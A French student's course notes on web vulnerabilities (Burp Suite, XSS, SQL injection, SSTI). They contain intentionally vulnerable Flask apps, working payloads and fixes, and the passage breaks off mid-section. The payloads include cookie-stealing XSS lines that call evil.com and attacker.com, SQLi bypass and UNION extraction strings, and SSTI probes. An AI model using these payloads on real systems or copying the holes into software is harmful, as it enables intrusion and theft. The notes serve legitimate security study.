# Les vulnérabilités web

**Module**: Web Security
**Formation**: Jedha Cybersecurity Fullstack

---

## Pourquoi j'étudie les vulnérabilités web

Comprendre comment une application web peut être attaquée est la base de tout travail en sécurité offensive et défensive. On ne peut pas défendre ce qu'on ne comprend pas attaquer. Ce module m'a permis de construire mes propres applications vulnérables en Flask, de les exploiter moi-même, et de comprendre comment les corriger.

Les quatre vulnérabilités couvertes dans ce module sont parmi les plus répandues dans les applications web réelles. Elles apparaissent régulièrement dans les rapports de pentest et dans l'OWASP Top 10.

<html><head></head><body><h1>Qu'est-ce qu'un Proxy?</h1>
<p>Un proxy c'est un intermédiaire entre moi et internet. Au lieu de me connecter directement à un serveur, je passe par le proxy. Il reçoit ma requête, la transmet au serveur cible, récupère la réponse et me la renvoie.</p>
<h2>Analogue simple</h2>
<p>Imagine que j'envoie une lettre. Deux scénarios:</p>
<p><strong>Sans proxy</strong>: Je mets mon adresse de retour, j'envoie directement au destinataire. Il sait qui je suis.</p>
<p><strong>Avec proxy</strong>: Je donne la lettre à un intermédiaire. Lui met son adresse comme expéditeur, l'envoie au destinataire. Le destinataire croit que c'est l'intermédiaire qui écrit.</p>
<h2>Comment ça marche techniquement</h2>
<ol>
<li>Je fais une requête HTTP vers google.com</li>
<li>La requête part vers le proxy (pas vers google.com)</li>
<li>Le proxy reçoit ma requête, la modifie si besoin (ajoute ses headers, change l'IP source)</li>
<li>Le proxy envoie la requête à google.com</li>
<li>Google répond au proxy</li>
<li>Le proxy me renvoie la réponse</li>
</ol>
<p>Du point de vue de google.com: c'est le proxy qui demande, pas moi. Mon IP réelle est cachée.</p>
<h2>Types de proxies</h2>
<p><strong>Forward Proxy</strong>: Je l'utilise pour camoufler ma vraie IP. J'envoie mes requêtes à travers lui.</p>
<p>Exemple: je veux rester anonyme sur internet / débloquer un site géo-bloqué / contourner un filtrage d'entreprise.</p>
<p><strong>Reverse Proxy</strong>: Le serveur l'utilise pour camoufler sa vraie IP et distribuer les requêtes. Les clients parlent au proxy, pas au serveur direct.</p>
<p>Exemple: Netflix utilise des reverse proxies (généralement nginx) pour accepter millions de requêtes et les distribuer à leurs serveurs internes. Je vois l'IP du proxy, pas du serveur Netflix.</p>
<h2>Cas d'usage réels</h2>
<p><strong>Anonymat</strong>: Je veux faire une action en ligne sans que ma vraie IP soit visible.</p>
<p><strong>Déblocage géographique</strong>: Un site refuse ma région. Je passe par un proxy dans la région autorisée.</p>
<p><strong>Filtrage d'entreprise</strong>: Mon ent filtre youtube.com. Un proxy me permet de contourner ça.</p>
<p><strong>Load balancing</strong>: Un serveur reçoit 10 000 req/sec. Le reverse proxy les distribue à 10 serveurs en arrière.</p>
<p><strong>Caching</strong>: Le proxy stocke les réponses en cache. Les requêtes suivantes sont plus rapides.</p>
<p><strong>Sécurité</strong>: Le reverse proxy inspecte les requêtes, bloque les malveillantes avant qu'elles atteignent le serveur.</p>
<h2>Ce qu'un proxy voit</h2>
<p>Un forward proxy voit:</p>
<ul>
<li>Mon adresse IP source (pas de secret là)</li>
<li>Mes headers HTTP</li>
<li>Mes cookies</li>
<li>Les URLs que je visite</li>
<li>Le contenu de mes requêtes (si elles ne sont pas chiffrées)</li>
</ul>
<p>Donc un proxy peut logger tout ce que je fais. C'est pour ça qu'utiliser un VPN (qui chiffre tout) c'est plus sûr qu'un proxy basique.</p>
<h2>Ce qu'un proxy ne voit pas (si HTTPS)</h2>
<p>Si je me connecte en HTTPS (padlock vert):</p>
<ul>
<li>Le proxy voit que je me connecte à google.com (il voit le header Host)</li>
<li>Mais il ne peut pas lire le contenu de ma requête ni de la réponse (c'est chiffré)</li>
</ul>
<p>C'est pour ça qu'un proxy entreprise qui veut filtrer HTTPS doit installer un certificat auto-signé sur mon ordi (man-in-the-middle légal).</p>
<h2>Différence: Proxy vs VPN</h2>

  | Proxy | VPN
-- | -- | --
Chiffrement | Non (sauf si explicite) | Oui, tout
Anonymat | Partiel | Total
Protection données | Faible | Forte
Vitesse | Rapide | Moins rapide
Usage | Déblocage sites, caching | Anonymat total, sécurité


<h2>Cas en cybersécurité</h2>
<p><strong>Pentest</strong>: Je veux analyzer les requêtes HTTP d'une appli. Je configure mon ordi pour envoyer tout via Burp Suite (proxy local). Je capture, je modifie, j'envoie. C'est le meilleur outil pour trouver les vulnérabilités web.</p>
<p><strong>Attaque MITM</strong>: Je positionne mon ordi comme proxy sur le réseau. Je capture le trafic non-chiffré des autres. C'est une attaque active.</p>
<p><strong>Logging</strong>: Un SOC déploie un proxy sur le réseau pour logger tout le trafic sortant. Ça permet de détecter si quelqu'un envoie des données sensibles dehors.</p>
<h2>Le point clef</h2>
<p>Un proxy c'est un point de contrôle. Quelque chose qui voit passer les données et peut:</p>
<ul>
<li>Les logger</li>
<li>Les modifier</li>
<li>Les bloquer</li>
<li>Les router vers ailleurs</li>
</ul>
<p>C'est pour ça que c'est crucial en cyber: un proxy bien placé c'est un super pouvoir de visibilité et de contrôle.</p></body></html><html><head></head><body><h1>Qu'est-ce qu'un Proxy?</h1>
<p>Un proxy c'est un intermédiaire entre moi et internet. Au lieu de me connecter directement à un serveur, je passe par le proxy. Il reçoit ma requête, la transmet au serveur cible, récupère la réponse et me la renvoie.</p>
<h2>Analogue simple</h2>
<p>Imagine que j'envoie une lettre. Deux scénarios:</p>
<p><strong>Sans proxy</strong>: Je mets mon adresse de retour, j'envoie directement au destinataire. Il sait qui je suis.</p>
<p><strong>Avec proxy</strong>: Je donne la lettre à un intermédiaire. Lui met son adresse comme expéditeur, l'envoie au destinataire. Le destinataire croit que c'est l'intermédiaire qui écrit.</p>
<h2>Comment ça marche techniquement</h2>
<ol>
<li>Je fais une requête HTTP vers google.com</li>
<li>La requête part vers le proxy (pas vers google.com)</li>
<li>Le proxy reçoit ma requête, la modifie si besoin (ajoute ses headers, change l'IP source)</li>
<li>Le proxy envoie la requête à google.com</li>
<li>Google répond au proxy</li>
<li>Le proxy me renvoie la réponse</li>
</ol>
<p>Du point de vue de google.com: c'est le proxy qui demande, pas moi. Mon IP réelle est cachée.</p>
<h2>Types de proxies</h2>
<p><strong>Forward Proxy</strong>: Je l'utilise pour camoufler ma vraie IP. J'envoie mes requêtes à travers lui.</p>
<p>Exemple: je veux rester anonyme sur internet / débloquer un site géo-bloqué / contourner un filtrage d'entreprise.</p>
<p><strong>Reverse Proxy</strong>: Le serveur l'utilise pour camoufler sa vraie IP et distribuer les requêtes. Les clients parlent au proxy, pas au serveur direct.</p>
<p>Exemple: Netflix utilise des reverse proxies (généralement nginx) pour accepter millions de requêtes et les distribuer à leurs serveurs internes. Je vois l'IP du proxy, pas du serveur Netflix.</p>
<h2>Cas d'usage réels</h2>
<p><strong>Anonymat</strong>: Je veux faire une action en ligne sans que ma vraie IP soit visible.</p>
<p><strong>Déblocage géographique</strong>: Un site refuse ma région. Je passe par un proxy dans la région autorisée.</p>
<p><strong>Filtrage d'entreprise</strong>: Mon ent filtre youtube.com. Un proxy me permet de contourner ça.</p>
<p><strong>Load balancing</strong>: Un serveur reçoit 10 000 req/sec. Le reverse proxy les distribue à 10 serveurs en arrière.</p>
<p><strong>Caching</strong>: Le proxy stocke les réponses en cache. Les requêtes suivantes sont plus rapides.</p>
<p><strong>Sécurité</strong>: Le reverse proxy inspecte les requêtes, bloque les malveillantes avant qu'elles atteignent le serveur.</p>
<h2>Ce qu'un proxy voit</h2>
<p>Un forward proxy voit:</p>
<ul>
<li>Mon adresse IP source (pas de secret là)</li>
<li>Mes headers HTTP</li>
<li>Mes cookies</li>
<li>Les URLs que je visite</li>
<li>Le contenu de mes requêtes (si elles ne sont pas chiffrées)</li>
</ul>
<p>Donc un proxy peut logger tout ce que je fais. C'est pour ça qu'utiliser un VPN (qui chiffre tout) c'est plus sûr qu'un proxy basique.</p>
<h2>Ce qu'un proxy ne voit pas (si HTTPS)</h2>
<p>Si je me connecte en HTTPS (padlock vert):</p>
<ul>
<li>Le proxy voit que je me connecte à google.com (il voit le header Host)</li>
<li>Mais il ne peut pas lire le contenu de ma requête ni de la réponse (c'est chiffré)</li>
</ul>
<p>C'est pour ça qu'un proxy entreprise qui veut filtrer HTTPS doit installer un certificat auto-signé sur mon ordi (man-in-the-middle légal).</p>
<h2>Différence: Proxy vs VPN</h2>

  | Proxy | VPN
-- | -- | --
Chiffrement | Non (sauf si explicite) | Oui, tout
Anonymat | Partiel | Total
Protection données | Faible | Forte
Vitesse | Rapide | Moins rapide
Usage | Déblocage sites, caching | Anonymat total, sécurité


<h2>Cas en cybersécurité</h2>
<p><strong>Pentest</strong>: Je veux analyzer les requêtes HTTP d'une appli. Je configure mon ordi pour envoyer tout via Burp Suite (proxy local). Je capture, je modifie, j'envoie. C'est le meilleur outil pour trouver les vulnérabilités web.</p>
<p><strong>Attaque MITM</strong>: Je positionne mon ordi comme proxy sur le réseau. Je capture le trafic non-chiffré des autres. C'est une attaque active.</p>
<p><strong>Logging</strong>: Un SOC déploie un proxy sur le réseau pour logger tout le trafic sortant. Ça permet de détecter si quelqu'un envoie des données sensibles dehors.</p>
<h2>Le point clef</h2>
<p>Un proxy c'est un point de contrôle. Quelque chose qui voit passer les données et peut:</p>
<ul>
<li>Les logger</li>
<li>Les modifier</li>
<li>Les bloquer</li>
<li>Les router vers ailleurs</li>
</ul>
<p>C'est pour ça que c'est crucial en cyber: un proxy bien placé c'est un super pouvoir de visibilité et de contrôle.</p></body></html>

---

## Table des matières

1. [Burp Suite: mon proxy d'interception](#1-burp-suite-mon-proxy-dinterception)
2. [XSS — Cross-Site Scripting](#2-xss--cross-site-scripting)
3. [SQL Injection](#3-sql-injection)
4. [Template Injection (SSTI)](#4-template-injection-ssti)
5. [Exploiter avec Burp Suite: cas pratiques](#5-exploiter-avec-burp-suite-cas-pratiques)
6. [Récapitulatif défensif](#6-récapitulatif-défensif)

---

# 1. Burp Suite: mon proxy d'interception


Burp Suite est l'outil central du pentesteur web. C'est un **proxy intercepteur**: il se place entre mon navigateur et l'application cible et me donne un contrôle total sur chaque requête HTTP qui passe.

Concrètement, quand je navigue sur un site, mon navigateur envoie des requêtes au serveur. Normalement je ne les vois pas. Avec Burp Suite, je les intercepte, je les lis, je les modifie, et seulement ensuite je les laisse partir vers le serveur.

```
Navigateur → [BURP SUITE] → Serveur web
                  ↑
            Je contrôle tout ici
```

## L'édition que j'utilise

J'utilise la **Community Edition** (gratuite), qui inclut:
- Proxy (interception de requêtes)
- Repeater (modifier et rejouer des requêtes)
- Intruder (automatiser des attaques, limité en mode démo)
- Decoder, Sequencer, Comparer


## L'outil Proxy: intercepter les requêtes

Le Proxy est l'outil de base. Pour l'utiliser:

1. Dans Burp Suite, je clique sur **Open Browser** (lance Chromium configuré automatiquement)
2. Je navigue vers la cible
3. J'active l'interception avec le bouton **Intercept**
4. Chaque requête est maintenant stoppée avant d'être envoyée

Quand une requête est interceptée, je vois tout:
```
GET /vulnerabilities/brute/?username=admin&password=test HTTP/1.1
Host: 10.10.1.45
Cookie: PHPSESSID=abc123; security=low
User-Agent: Mozilla/5.0...
```

Je peux modifier n'importe quel champ avant de cliquer **Forward** pour laisser passer.

### L'onglet HTTP History

Même sans activer l'interception, Burp enregistre toutes les requêtes dans l'onglet **HTTP History**. C'est très utile pour voir ce que l'application envoie en arrière-plan.

## L'outil Repeater: rejouer des requêtes

Le Repeater me permet de modifier et renvoyer une requête autant de fois que je veux, sans passer par le navigateur.

**Workflow**:
1. J'intercepte une requête dans le Proxy
2. Clic droit → **Send to Repeater**
3. Dans l'onglet Repeater, je modifie la requête
4. Je clique **Send** et j'analyse la réponse
5. Je recommence avec des paramètres différents

C'est l'outil que j'utilise pour tester manuellement des payloads XSS, SQLi, etc.

## L'outil Intruder: automatiser des attaques

L'Intruder automatise les attaques en faisant varier un ou plusieurs paramètres selon une liste.

**Workflow**:
1. J'intercepte une requête → **Send to Intruder**
2. Je marque les paramètres à faire varier avec des symboles `§`
   ```
   username=§admin§&password=§password§
   ```
3. Je choisis le type d'attaque:
   - **Sniper**: teste une position à la fois
   - **Battering Ram**: même payload dans toutes les positions
   - **Pitchfork**: différentes listes pour différentes positions
   - **Cluster Bomb**: toutes les combinaisons possibles (j'utilise ça pour le brute force)
4. Je configure les payloads (listes de mots, nombres...)
5. Je lance l'attaque et je cherche les anomalies dans les réponses (longueur différente, status code différent)

---

# 2. XSS — Cross-Site Scripting

## Ce que j'ai compris

XSS (Cross-Site Scripting) est une vulnérabilité qui permet à un attaquant d'**injecter du code JavaScript** dans une page web consultée par d'autres utilisateurs. Ce code s'exécute dans le navigateur de la victime, pas sur le serveur.

**Conséquences concrètes**:
- Voler les cookies de session (et donc prendre le contrôle du compte)
- Rediriger la victime vers un site malveillant
- Modifier le contenu de la page (phishing)
- Enregistrer les frappes clavier (keylogger)
- Lancer des actions à la place de la victime (CSRF)

## Les 3 types de XSS

### Type 1: XSS Réfléchi (Reflected XSS)

Le payload est dans l'URL. L'attaquant envoie un lien piégé à la victime. Quand la victime clique, le script dans l'URL est renvoyé par le serveur et exécuté dans son navigateur.

```
URL malveillante:
http://example.com/?name=<script>alert(document.cookie)</script>

Le serveur répond:
<h1>Bonjour, <script>alert(document.cookie)</script>!</h1>

Le navigateur exécute le script → Cookie volé
```

**Caractéristique**: Le payload n'est pas stocké. Il faut que la victime clique sur le lien piégé.

---

### Type 2: XSS Stocké (Stored XSS)

Le payload est stocké sur le serveur (base de données). Il s'exécute automatiquement chaque fois qu'un utilisateur visite la page affectée, sans avoir besoin d'un lien piégé.

```
Attaquant poste un commentaire:
"Super article! <script>fetch('https://evil.com/steal?c='+document.cookie)</script>"

Ce commentaire est sauvegardé en BDD.
Chaque visiteur de la page déclenche le script.
```

**Caractéristique**: C'est le plus dangereux. Il affecte tous les utilisateurs qui consultent la page, pas seulement ceux qui cliquent sur un lien.

---

### Type 3: XSS DOM-based

La modification se fait entièrement côté client via JavaScript. Le serveur n'est pas impliqué dans l'injection. Le DOM (Document Object Model) de la page est manipulé directement.

```javascript
// Code vulnérable côté client
document.getElementById('output').innerHTML = location.hash.slice(1);

// Si l'URL est: http://example.com/#<img src=x onerror=alert(1)>
// Le script s'exécute sans passer par le serveur
```

---

## Je construis ma propre vulnérabilité XSS

### Version simple (Flask)

```python
from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route('/')
def index():
    name = request.args.get('name', 'Visiteur')
    # VULNÉRABLE: l'input est injecté directement dans le HTML
    return render_template_string(f"<h1>Bonjour, {name}!</h1>")

if __name__ == '__main__':
    app.run(debug=True)
```

Je visite `http://localhost:5000/?name=<script>alert('XSS')</script>` → Le script s'exécute.

**Pourquoi c'est vulnérable**: La f-string construit le HTML avec l'input utilisateur brut. Le navigateur reçoit du HTML contenant un `<script>`, et l'exécute.

---

### Version complète: système de commentaires vulnérable

```python
import sqlite3
from flask import Flask, make_response, redirect, render_template_string, request, url_for

app = Flask(__name__)

def get_db():
    conn = sqlite3.connect('comments.db')
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    with get_db() as db:
        db.execute('''
            CREATE TABLE IF NOT EXISTS comments
            (id INTEGER PRIMARY KEY, author TEXT, content TEXT)
        ''')
        db.commit()

# VULNÉRABLE: autoescape désactivé!
page_template = '''
<!DOCTYPE html>
{% autoescape false %}
<html>
<body>
    <h1>Commentaires</h1>

    <!-- XSS RÉFLÉCHI: la recherche est affichée directement -->
    <form action="/" method="get">
        <input type="text" name="search" value="{{ search_query }}">
        <button>Rechercher</button>
    </form>

    {% if search_query %}
    <p>Résultats pour: {{ search_query }}</p>
    {% endif %}

    <!-- XSS STOCKÉ: les commentaires sont affichés sans échappement -->
    <form action="/comment" method="post">
        <input type="text" name="author" placeholder="Votre nom">
        <textarea name="content" placeholder="Votre commentaire"></textarea>
        <button>Poster</button>
    </form>

    {% for comment in comments %}
    <div>
        <strong>{{ comment.author }}</strong>: {{ comment.content }}
    </div>
    {% endfor %}
</body>
</html>
{% endautoescape %}
'''

@app.route('/')
def index():
    init_db()
    search_query = request.args.get('search', '')
    db = get_db()
    if search_query:
        comments = db.execute(
            'SELECT * FROM comments WHERE content LIKE ?',
            ('%' + search_query + '%',)
        ).fetchall()
    else:
        comments = db.execute('SELECT * FROM comments').fetchall()
    response = make_response(render_template_string(
        page_template, comments=comments, search_query=search_query
    ))
    response.set_cookie('user', 'admin')
    return response

@app.route('/comment', methods=['POST'])
def add_comment():
    author = request.form.get('author', 'Anonyme')
    content = request.form.get('content', '')
    if content:
        with get_db() as db:
            db.execute(
                'INSERT INTO comments (author, content) VALUES (?, ?)',
                (author, content)
            )
    return redirect(url_for('index'))

if __name__ == '__main__':
    app.run(debug=True)
```

---

## Comment j'exploite XSS

### XSS Réfléchi: via la recherche

```
# Voler les cookies via la fonctionnalité de recherche
http://localhost:5000/?search=<img src="x" onerror="alert(document.cookie)">
```

**Pourquoi `<img>` et pas `<script>`?** Les filtres de sécurité bloquent souvent `<script>`, mais oublient les autres balises. L'attribut `onerror` se déclenche quand l'image ne charge pas — et `src="x"` ne charge jamais.

### XSS Stocké: via le formulaire de commentaire

Je poste ce commentaire dans le formulaire:
```html
<script>
    fetch('https://attacker.com/steal?cookie=' + document.cookie)
</script>
```

Ce script est sauvegardé en base. Chaque visiteur déclenche l'envoi de ses cookies vers mon serveur.

### Vecteurs d'exécution que j'ai appris

```html
<!-- Via balise script (bloqué par beaucoup de filtres) -->
<script>alert('XSS')</script>

<!-- Via attribut onerror d'une image -->
<img src="x" onerror="alert('XSS')">

<!-- Via SVG -->
<svg onload="alert('XSS')">

<!-- Via body -->
<body onload="alert('XSS')">

<!-- Via lien javascript -->
<a href="javascript:alert('XSS')">Cliquer ici</a>

<!-- Via iframe -->
<iframe src="javascript:alert('XSS')"></iframe>

<!-- Via attribut de style (vieux navigateurs) -->
<div style="background:expression(alert('XSS'))">
```

---

## Comment je corrige XSS

### Correction 1: Activer l'autoescape Jinja2

Le plus simple. Dans le template, remplacer:
```html
{% autoescape false %}
```
par:
```html
{% autoescape true %}
```

Ou mieux: utiliser `render_template()` avec des fichiers `.html` séparés. L'autoescape est activé par défaut dans les fichiers `.html`.

### Correction 2: Utiliser render_template() avec des fichiers séparés

```python
# MAUVAIS: render_template_string avec f-string
return render_template_string(f"<h1>Bonjour, {name}!</h1>")

# BON: fichier template séparé avec autoescape par défaut
return render_template('index.html', name=name)
```

### Correction 3: Échapper manuellement les inputs

```python
from markupsafe import escape

@app.route('/comment', methods=['POST'])
def add_comment():
    author = escape(request.form.get('author', 'Anonyme'))
    content = escape(request.form.get('content', ''))
    # Maintenant <script> devient &lt;script&gt; → inoffensif
```

### Correction 4: Content Security Policy (CSP)

Le CSP est un header HTTP qui dit au navigateur quels scripts il a le droit d'exécuter.

```python
@app.route('/')
def index():
    response = make_response(render_template('index.html', ...))
    # Autoriser seulement les scripts du même domaine
    response.headers['Content-Security-Policy'] = "script-src 'self'"
    return response
```

Même si un attaquant injecte `<script>alert(1)</script>`, le navigateur refuse de l'exécuter car il ne vient pas de 'self' (le domaine du site).

---

# 3. SQL Injection

## Ce que j'ai compris

SQL Injection (SQLi) permet à un attaquant d'**injecter des instructions SQL** dans les champs de saisie d'une application. Ces instructions sont exécutées directement par la base de données.

**Conséquences concrètes**:
- Contourner l'authentification (se connecter sans mot de passe)
- Extraire toutes les données de la base (usernames, passwords, données privées)
- Modifier ou supprimer des données
- Dans certains cas: exécuter des commandes système

## Les types d'injection SQL

### Type 1: SQLi Classique (In-Band)

Les données extraites sont visibles directement dans la réponse de l'application. C'est le plus simple à exploiter.

**SQLi basée sur les erreurs**: on provoque une erreur qui révèle des infos sur la structure de la BDD.

**SQLi basée sur UNION**: on combine la requête originale avec une requête injectée pour afficher des données d'autres tables.

### Type 2: SQLi Aveugle (Blind)

L'application n'affiche pas les données directement. On déduit les résultats indirectement.

**Boolean-based**: la page répond différemment selon si la condition est vraie ou fausse.
```sql
' AND 1=1 --    → Page normale (vraie)
' AND 1=2 --    → Page vide ou erreur (fausse)
```

**Time-based**: on mesure le temps de réponse pour déduire si la condition est vraie.
```sql
' AND SLEEP(5) --    → Si la page met 5s à répondre, la condition était vraie
```

### Type 3: SQLi Hors Bande (Out-of-Band)

L'attaquant force la BDD à envoyer les données vers un serveur externe (DNS, HTTP). Moins courant mais très dangereux.

---

## Je construis ma propre vulnérabilité SQLi

### Version simple: bypass d'authentification

```python
import sqlite3
from flask import Flask, request, render_template_string, redirect, url_for

app = Flask(__name__)

def init_db():
    conn = sqlite3.connect('users.db')
    c = conn.cursor()
    c.execute('''
        CREATE TABLE IF NOT EXISTS users
        (id INTEGER PRIMARY KEY, username TEXT, password TEXT)
    ''')
    c.execute("INSERT OR IGNORE INTO users VALUES (1, 'admin', 'secretpass')")
    c.execute("INSERT OR IGNORE INTO users VALUES (2, 'user', 'userpass')")
    conn.commit()
    conn.close()

login_template = '''
<!DOCTYPE html>
<html>
<body>
    <h1>Connexion</h1>
    <form action="/login" method="post">
        <input type="text" name="username" placeholder="Nom d'utilisateur"><br>
        <input type="password" name="password" placeholder="Mot de passe"><br>
        <button>Connexion</button>
    </form>
    {% if error %}<p style="color:red">{{ error }}</p>{% endif %}
    {% if success %}<p style="color:green">{{ success }}</p>{% endif %}
</body>
</html>
'''

@app.route('/')
def index():
    return render_template_string(login_template, error=None, success=None)

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username', '')
    password = request.form.get('password', '')

    conn = sqlite3.connect('users.db')
    cursor = conn.cursor()

    # VULNÉRABLE: concaténation directe dans la requête SQL
    query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
    cursor.execute(query)
    user = cursor.fetchone()
    conn.close()

    if user:
        return render_template_string(login_template, error=None,
                                      success=f"Bienvenue, {username}!")
    else:
        return render_template_string(login_template,
                                      error="Identifiants incorrects", success=None)

if __name__ == '__main__':
    init_db()
    app.run(debug=True)
```

---

### Version avancée: extraction de données via UNION

```python
import sqlite3
from flask import Flask, request, render_template_string

app = Flask(__name__)

def get_db():
    conn = sqlite3.connect('products.db')
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    with get_db() as db:
        db.execute('''
            CREATE TABLE IF NOT EXISTS products
            (id INTEGER PRIMARY KEY, name TEXT, price REAL, description TEXT)
        ''')
        db.execute("INSERT OR IGNORE INTO products VALUES (1, 'Laptop', 999.99, 'Laptop haute perf')")
        db.execute("INSERT OR IGNORE INTO products VALUES (2, 'Smartphone', 499.99, 'Dernier modèle')")

        # Table secrète que l'utilisateur ne devrait pas voir
        db.execute('''
            CREATE TABLE IF NOT EXISTS secrets
            (id INTEGER PRIMARY KEY, key TEXT, value TEXT)
        ''')
        db.execute("INSERT OR IGNORE INTO secrets VALUES (1, 'api_key', 'supersecretapikey123')")
        db.execute("INSERT OR IGNORE INTO secrets VALUES (2, 'admin_password', 'adminpassword456')")
        db.commit()

template = '''
<!DOCTYPE html>
<html>
<body>
    <h1>Recherche de produits</h1>
    <form action="/" method="get">
        <input type="text" name="search" value="{{ search_query }}">
        <button>Rechercher</button>
    </form>
    <ul>
    {% for product in products %}
        <li><strong>{{ product.name }}</strong> — {{ product.price }}€<br>{{ product.description }}</li>
    {% endfor %}
    </ul>
</body>
</html>
'''

@app.route('/')
def index():
    init_db()
    search_query = request.args.get('search', '')
    db = get_db()
    # VULNÉRABLE: concaténation directe
    query = f"SELECT * FROM products WHERE name LIKE '%{search_query}%' OR description LIKE '%{search_query}%'"
    products = db.execute(query).fetchall()
    return render_template_string(template, products=products, search_query=search_query)

if __name__ == '__main__':
    app.run(debug=True, port=5001)
```

---

## Comment j'exploite SQL Injection

### Bypass d'authentification

Je mets dans le champ username:
```
admin'--
```

La requête générée devient:
```sql
SELECT * FROM users WHERE username='admin'--' AND password='nimportequoi'
```

Le `--` commente tout ce qui suit. La vérification du mot de passe est ignorée. Je suis connecté en tant qu'admin sans connaître le mot de passe.

Autres payloads de bypass:
```sql
' OR '1'='1       → Toujours vrai, retourne tous les utilisateurs
' OR 1=1 --       → Même idée
admin' --          → Accès direct au compte admin
```

---

### Extraction de données (UNION SELECT): étape par étape

**Étape 1: Confirmer le type de base de données**
```
' UNION SELECT 1,sqlite_version(),3,4--
```
→ Retourne la version SQLite. Confirme qu'on utilise SQLite.

Pour MySQL/PostgreSQL:
```sql
' UNION SELECT @@version--     -- MySQL
' UNION SELECT version()--     -- PostgreSQL
```

---

**Étape 2: Découvrir les tables existantes**
```
' UNION SELECT null, name, null, type FROM sqlite_master WHERE type='table'--
```
→ Retourne la liste des tables: `products`, `secrets`.

Pour MySQL:
```sql
' UNION SELECT null, table_name, null, null FROM information_schema.tables--
```

---

**Étape 3: Extraire la structure d'une table**
```
' UNION SELECT null, sql, null, null FROM sqlite_master WHERE tbl_name='secrets'--
```
→ Retourne le CREATE TABLE, qui révèle les noms de colonnes: `id`, `key`, `value`.

---

**Étape 4: Extraire les données**
```
' UNION SELECT id, key as name, value as price, 'LEAKED' as description FROM secrets--
```
→ Affiche les clés API et mots de passe secrets dans les colonnes de la page produit.

**Comment UNION fonctionne**:
```sql
-- Requête originale:
SELECT * FROM products WHERE name LIKE '%PAYLOAD%'

-- Après injection:
SELECT * FROM products WHERE name LIKE '%'
UNION SELECT id, key, value, 'leaked' FROM secrets--
AND description LIKE '%'

-- Le UNION combine les résultats des deux SELECT
-- Les données de "secrets" s'affichent comme si c'étaient des produits
```

---

## Comment je corrige SQL Injection

### Correction 1: Requêtes paramétrées (la vraie solution)

Au lieu de construire la requête avec une f-string, j'utilise des `?` comme placeholders. SQLite (et tous les autres SGBDR) traitent alors les valeurs comme des **données**, jamais comme du **code SQL**.

```python
# VULNÉRABLE: concaténation directe
query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
cursor.execute(query)

# SÉCURISÉ: requête paramétrée
query = "SELECT * FROM users WHERE username=? AND password=?"
cursor.execute(query, (username, password))
```

Si quelqu'un entre `admin'--` comme username, la requête paramétrée cherche littéralement un utilisateur dont le nom est `admin'--` (avec l'apostrophe et les tirets). L'injection est impossible.

Pour la recherche:
```python
# SÉCURISÉ
query = "SELECT * FROM products WHERE name LIKE ? OR description LIKE ?"
search_param = f"%{search_query}%"
products = db.execute(query, (search_param, search_param)).fetchall()
```

### Correction 2: ORM (SQLAlchemy)

Un ORM génère les requêtes SQL automatiquement et gère la sécurité. On n'écrit plus de SQL à la main.

```python
from flask_sqlalchemy import SQLAlchemy

db = SQLAlchemy()

class User(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String(80))
    password = db.Column(db.String(120))

# Requête sécurisée automatiquement par l'ORM
user = User.query.filter_by(username=username, password=password).first()
```

### Correction 3: Validation et moindre privilège

```python
# Valider que l'input est un entier (pour les IDs)
user_id = request.args.get('id', '')
if not user_id.isdigit():
    return "ID invalide", 400

# En base de données: l'utilisateur app ne devrait avoir que SELECT sur les tables nécessaires
# PAS de DROP, DELETE, ou accès aux tables sensibles
```

---

# 4. Template Injection (SSTI)

## Ce que j'ai compris

Server-Side Template Injection (SSTI) est une vulnérabilité qui se produit quand une entrée utilisateur est intégrée directement dans la **structure du template** au lieu d'être passée comme une **variable de données**.

Le moteur de template (Jinja2 pour Flask) interprète alors l'input comme du code à exécuter, pas comme du texte à afficher.

**Différence fondamentale**:
```python
# MAUVAIS: l'input construit le template
template = f"<h1>Bonjour, {name}!</h1>"
return render_template_string(template)

# BON: l'input est une variable du template
return render_template('index.html', name=name)
```

Dans le premier cas, si `name = "{{7*7}}"`, Jinja2 calcule l'expression et affiche `49`. C'est une SSTI.

**Conséquences concrètes** (les plus graves de ce module):
- Lire des fichiers système (`/etc/passwd`)
- Exécuter des commandes arbitraires sur le serveur
- Prise de contrôle complète du serveur (RCE)

## Types de Template Injection

### SSTI (Server-Side Template Injection)

L'injection se passe sur le serveur. Moteurs concernés: Jinja2 (Python/Flask), Twig (PHP), FreeMarker (Java), EJS (JavaScript).

### CSTI (Client-Side Template Injection)

L'injection se passe dans le navigateur. Concerne de vieux frameworks JavaScript (AngularJS versions anciennes). Moins dangereux que SSTI mais peut contourner les protections XSS.

---

## Je construis ma propre vulnérabilité SSTI

```python
from flask import Flask, request, render_template_string, render_template
import os

app = Flask(__name__)

# Route SÉCURISÉE: l'input est passé comme variable
@app.route('/safe')
def safe():
    name = request.args.get('name', 'Visiteur')
    return render_template('safe.html', user_name=name)

# Route VULNÉRABLE: l'input est intégré dans le template via f-string
@app.route('/unsafe')
def unsafe():
    name = request.args.get('name', 'Visiteur')
    # L'erreur est ici: on construit le template avec l'input utilisateur
    template = f"<h2>Bonjour, {name}!</h2>"
    return render_template_string(template)

if __name__ == '__main__':
    if not os.path.exists('templates'):
        os.makedirs('templates')
    with open('templates/safe.html', 'w') as f:
        f.write('<html><body><h2>Bonjour, {{ user_name }}!</h2></body></html>')
    app.run(debug=True)
```

---

## Comment j'exploite SSTI (Jinja2): étape par étape

### Étape 1: Détecter la vulnérabilité

Je teste une expression mathématique avec la syntaxe Jinja2:

```
http://localhost:5000/unsafe?name={{7*7}}
```

- Affiche `Bonjour, 49!` → SSTI confirmée (Jinja2 a calculé 7*7)
- Affiche `Bonjour, {{7*7}}!` → Pas de SSTI

---

### Étape 2: Identifier le moteur de template

```
http://localhost:5000/unsafe?name={{7*'7'}}
```

- Affiche `7777777` → Jinja2/Python (multiplication de string)
- Affiche `49` → Moteur JavaScript (conversion de type)

---

### Étape 3: Explorer les objets disponibles

```
http://localhost:5000/unsafe?name={{config}}
```
→ Affiche la configuration Flask (SECRET_KEY, DEBUG mode, etc.)

```
http://localhost:5000/unsafe?name={{self}}
```
→ Infos sur l'objet template

---

### Étape 4: Exécuter des commandes (RCE)

C'est la partie la plus avancée. Je navigue dans la hiérarchie des objets Python pour trouver `subprocess.Popen`.

```
